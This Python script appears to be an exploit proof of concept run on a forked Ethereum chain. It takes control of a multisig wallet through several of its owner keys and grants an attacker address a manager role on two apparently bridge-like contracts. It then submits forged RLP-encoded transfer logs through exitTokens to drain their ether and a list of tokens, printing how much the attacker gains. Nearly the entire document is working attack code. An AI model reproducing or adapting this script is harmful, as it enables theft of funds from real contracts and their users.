from lib import *
import sys
f=Fork(BLK,8651)
try:
    S='0xfa7d2a996ac6350f4b56c043112da0366a59b74c'; E='0x40ec5b33f54e0e8a33a975908c5ba1c14e5bbbdf'; ET='0x8484ef722627bf18ca5ae6bcf031c23e6e922b30'; MG=keccak(text='MANAGER_ROLE'); T0=keccak(text='Transfer(address,address,uint256)')
    ow=[o for o in OW(f,S) if f.rpc('eth_getCode',[o,'latest'])=='0x']; k=ow[:5]; print('version',bytes.fromhex(f.sc(S,'VERSION()')[2:])[64:72],'threshold',int(f.sc(S,'getThreshold()'),16),'keys used',k)
    print('guard slot',f.rpc('eth_getStorageAt',[S,'0x4a204f620c8c5ccdca3fd54d003badd85ba500436a431f0cbda4f558c93c34c8','latest']),'modules',f.sc(S,'getModulesPaginated(address,uint256)',('0x'+'0'*39+'1',10))[-128:])
    g=cd('grantRole(bytes32,address)',(MG,ATT)); print('one key short / last key not an owner:',missing(f,S,E,g,ow,5),flush=True)
    def rlp(x):
        if isinstance(x,list): b=b''.join(map(rlp,x)); o=0xc0
        else:
            b=x; o=0x80
            if len(b)==1 and b[0]<0x80: return b
        return bytes([o+len(b)])+b if len(b)<56 else bytes([o+55+(len(b).bit_length()+7)//8])+len(b).to_bytes((len(b).bit_length()+7)//8,'big')+b
    p=lambda a:bytes(12)+bytes.fromhex(a[2:])
    ex=lambda t,a:cd('exitTokens(address,address,bytes)',(ATT,t,rlp([bytes.fromhex(t[2:]),[T0,p(ATT),bytes(32)],a.to_bytes(32,'big')])))
    t0=int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16)
    for c in(ET,E): r=exe(f,S,c,g,k); print('grant role on',c[:10],r['ok'],r.get('why','') and why(r),flush=True)
    b=int(f.rpc('eth_getBalance',[ET,'latest']),16); a0=int(f.rpc('eth_getBalance',[ATT,'latest']),16); r=f.tx(ATT,ET,ex('0x'+'ee'*20,b)); print('ether before',b/1e18,'after',int(f.rpc('eth_getBalance',[ET,'latest']),16),r['ok'],flush=True)
    for n,t,d in json.load(open('toks.json')):
        b=bal(f,t,E)
        if not b: continue
        r=f.tx(ATT,E,ex(t,b)); print(n,b/10**d,'ok' if r['ok'] else why(r),'left',bal(f,t,E),'got',bal(f,t,ATT)/10**d,flush=True)
    print('seconds of chain time',int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16)-t0)
finally: f.close()
